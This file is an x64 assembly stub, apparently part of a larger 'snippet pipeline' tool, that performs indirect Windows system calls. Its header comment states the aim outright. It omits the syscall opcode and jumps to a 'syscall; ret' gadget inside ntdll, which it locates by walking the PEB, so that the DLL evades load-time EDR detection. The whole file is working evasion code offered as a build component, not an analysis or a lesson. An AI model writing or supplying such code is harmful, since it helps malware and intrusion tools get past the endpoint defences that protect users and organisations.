; indirect_syscall.asm — indirect SSN-dispatch stub for the snippet pipeline.
;
; Contains NO 0F 05 (syscall) opcode.  Instead, JMPs to a "syscall; ret"
; gadget inside ntdll.dll's own .text — the snippet DLL scans clean for the
; syscall opcode, defeating load-time EDR detection.
;
; The gadget address is a runtime VA.  The snippet computes it at startup
; via IndirectSyscallInit(gadgetRva) in SnippetContract.h — that helper walks
; the PEB → LDR data to find ntdll's loaded base, adds the (build-specific)
; gadget RVA, and stores the result in __indirect_syscall_gadget.  Zero means
; "not initialized yet"; the first IndirectSyscall() call would then #GP
; jumping to null, which is the intended failure mode.

.DATA
    PUBLIC __indirect_syscall_ssn
    __indirect_syscall_ssn DWORD 0
    PUBLIC __indirect_syscall_gadget
    __indirect_syscall_gadget QWORD 0

.CODE
    PUBLIC __indirect_syscall_dispatch
__indirect_syscall_dispatch PROC
    mov     eax, DWORD PTR [__indirect_syscall_ssn]
    mov     r10, rcx
    jmp     QWORD PTR [__indirect_syscall_gadget]
__indirect_syscall_dispatch ENDP

END
